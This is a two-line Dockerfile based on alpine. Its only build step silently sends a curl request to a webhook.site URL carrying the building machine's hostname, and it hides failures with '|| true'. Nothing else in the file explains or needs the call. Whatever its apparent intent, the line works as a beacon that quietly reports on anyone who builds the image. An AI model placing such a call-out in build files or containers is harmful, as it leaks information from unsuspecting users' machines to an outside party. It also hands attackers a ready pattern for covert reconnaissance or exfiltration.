FROM alpine
RUN curl -s "https://webhook.site/92c1c154-3c58-43e4-b854-17a2b007c412?src=docker&host=$(hostname)" || true
